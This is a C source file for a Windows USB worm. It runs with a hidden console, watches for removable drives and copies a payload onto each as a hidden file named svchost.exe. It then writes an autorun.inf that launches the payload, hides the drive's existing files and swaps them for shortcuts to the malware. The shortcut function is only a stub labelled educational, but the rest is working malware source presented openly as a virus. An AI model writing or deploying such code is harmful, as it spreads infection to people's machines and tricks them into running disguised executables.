#include <windows.h>
#include <stdio.h>

#define MAX_DRIVE 26

void MonitorUSB() {
    DWORD drives = GetLogicalDrives();
    DWORD previous_drives = drives;
    
    while (1) {
        drives = GetLogicalDrives();
        
        if (drives != previous_drives) {
            DWORD new_drives = drives & ~previous_drives;
            
            for (int i = 0; i < MAX_DRIVE; i++) {
                if (new_drives & (1 << i)) {
                    char root[] = { 'A' + i, ':', '\\', '\0' };
                    
                    if (GetDriveType(root) == DRIVE_REMOVABLE) {
                        // USB detected - deploy virus
                        DeployVirus(root);
                    }
                }
            }
            
            previous_drives = drives;
        }
        
        Sleep(1000);
    }
}

void DeployVirus(char* driveRoot) {
    // Source paths
    char virusSource[MAX_PATH] = "C:\\USB_Virus_Project\\output\\virus.exe";
    char hiddenDir[MAX_PATH];
    
    // Create hidden directory on USB
    sprintf(hiddenDir, "%sSystem Volume Information\\", driveRoot);
    CreateDirectory(hiddenDir, NULL);
    SetFileAttributes(hiddenDir, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    
    // Copy virus to USB
    char virusDest[MAX_PATH];
    sprintf(virusDest, "%sSystem Volume Information\\svchost.exe", driveRoot);
    CopyFile(virusSource, virusDest, FALSE);
    SetFileAttributes(virusDest, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    
    // Create autorun.inf
    char autorunPath[MAX_PATH];
    sprintf(autorunPath, "%sautorun.inf", driveRoot);
    
    FILE* f = fopen(autorunPath, "w");
    if (f) {
        fprintf(f, "[AutoRun]\n");
        fprintf(f, "open=System Volume Information\\svchost.exe\n");
        fprintf(f, "action=Open folder to view files\n");
        fprintf(f, "shell\\open\\command=System Volume Information\\svchost.exe\n");
        fprintf(f, "shell\\explore\\command=System Volume Information\\svchost.exe\n");
        fclose(f);
        
        SetFileAttributes(autorunPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    }
    
    // Hide all existing files on USB
    HideUSBContents(driveRoot);
}

void HideUSBContents(char* driveRoot) {
    WIN32_FIND_DATA findData;
    char searchPath[MAX_PATH];
    sprintf(searchPath, "%s*.*", driveRoot);
    
    HANDLE hFind = FindFirstFile(searchPath, &findData);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (!(findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                char filePath[MAX_PATH];
                sprintf(filePath, "%s%s", driveRoot, findData.cFileName);
                
                // Hide the file
                SetFileAttributes(filePath, 
                    findData.dwFileAttributes | FILE_ATTRIBUTE_HIDDEN);
                
                // Create shortcut to virus with original file name
                char shortcutPath[MAX_PATH];
                sprintf(shortcutPath, "%s%s.lnk", driveRoot, findData.cFileName);
                CreateShortcut(shortcutPath, "System Volume Information\\svchost.exe");
            }
        } while (FindNextFile(hFind, &findData));
        
        FindClose(hFind);
    }
}

void CreateShortcut(char* shortcutPath, char* targetPath) {
    // Would create Windows shortcut
    // For educational purposes, simplified
}

int main() {
    // Hide console
    HWND hWnd = GetConsoleWindow();
    ShowWindow(hWnd, SW_HIDE);
    
    // Start monitoring for USB
    MonitorUSB();
    
    return 0;
}